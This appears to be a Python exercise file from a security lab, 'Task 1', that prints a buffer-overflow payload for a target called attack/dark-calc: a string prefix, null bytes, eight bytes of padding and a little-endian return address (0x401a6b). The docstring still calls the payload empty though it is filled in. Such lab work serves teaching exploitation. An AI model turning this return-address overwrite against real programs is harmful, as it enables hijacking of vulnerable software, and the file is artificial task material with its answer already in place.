#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload = b"attack/malware" + b"\x00\x00" + b"B"*8 + (0x401a6b).to_bytes(8, "little")

sys.stdout.buffer.write(payload)
